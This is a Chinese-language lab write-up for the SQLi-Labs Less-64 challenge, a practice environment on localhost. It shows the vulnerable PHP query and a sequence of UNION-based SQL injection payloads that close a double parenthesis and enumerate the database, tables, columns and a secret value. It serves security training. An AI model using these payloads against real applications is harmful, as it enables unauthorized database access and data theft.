# SQLi-Labs Less-64 Challenge-11 通关笔记

> Challenge-11 = **两层括号（无引号）**，没有报错输出。

---

## 一、基本信息

| 项目 | 内容 |
| --- | --- |
| 关卡 | Less-64 (Challenge-11) |
| 地址 | `http://localhost/sqli-labs/Less-64/` |
| 闭合 | **`))`** |
| 报错 | ❌ 没有 |
| 限制 | 10 次 |

---

## 二、后台代码

```php
$sql = "SELECT * FROM security.users WHERE id=(($id)) LIMIT 0,1";
```

**数字型 + 两层括号 → 闭合 `))`**

---

## 三、payload

```
?id=-1)) union select 0,2,3 -- 
?id=-1)) union select 0,database(),3 -- 
?id=-1)) union select 0,group_concat(table_name),3
from information_schema.tables where table_schema=database() -- 
?id=-1)) union select 0,group_concat(column_name),3
from information_schema.columns where table_name='<表名>' and table_schema=database() -- 
?id=-1)) union select 0,<secret_XXXX>,3 from <表名> -- 
```

---

## 四、踩坑

- 两个右括号，少一个都不行
- 没有报错
- 第一列给 0

---

## 五、总结

| 要点 | 内容 |
| --- | --- |
| 闭合 | `))` |
| 手法 | union |
